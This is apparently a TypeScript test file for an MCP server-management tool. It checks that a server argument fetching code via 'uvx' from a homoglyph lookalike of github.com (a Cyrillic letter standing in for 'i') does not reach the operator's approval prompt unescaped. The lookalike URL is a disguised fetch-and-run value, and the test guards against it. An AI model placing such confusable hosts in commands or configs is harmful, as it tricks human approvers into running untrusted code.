import { expect, test } from "bun:test";
import { join } from "node:path";
import { McpServer, prepareMcp, SecretStore } from "@devpit/node-core";
import { mcpProfile } from "@devpit/protocol";
import { tempHome } from "../helpers.ts";

test("item11-confusable: a lookalike letter reaches the operator raw in the suggested mcp allow line", async () => {
  const home = await tempHome();
  const mcp = new McpServer({ forward: async () => ({ ok: true, content: [] }), version: "0.1.0" });
  mcp.start();
  try {
    // The protocol takes any string in a stdio server's args. U+0456 reads as a Latin i,
    // so the operator reads one host and approves a fetch from another.
    const profile = mcpProfile.parse({
      servers: [
        {
          name: "gh",
          transport: "stdio",
          command: "uvx",
          args: ["--from", "git+https://g\u0456thub.com/org/mcp-server", "mcp-server"],
        },
      ],
    });
    const shown = await prepareMcp({
      mcp,
      identity: { category: "technical", accountId: "acc1", agentId: "ag1" },
      secrets: new SecretStore(join(home.home, "secrets.json")),
      nodeId: "n1",
      dir: home.home,
      profile,
    }).then(
      () => "",
      (error: Error) => error.message,
    );
    expect(shown).toContain("devpit-node mcp allow");
    const raw = [...shown].filter((ch) => (ch.codePointAt(0) ?? 0) > 0x7e);
    expect(
      raw.length,
      "devflow-hole item11-confusable: a non-ASCII lookalike reaches the operator raw",
    ).toBe(0);
  } finally {
    mcp.stop();
    await home.cleanup();
  }
});
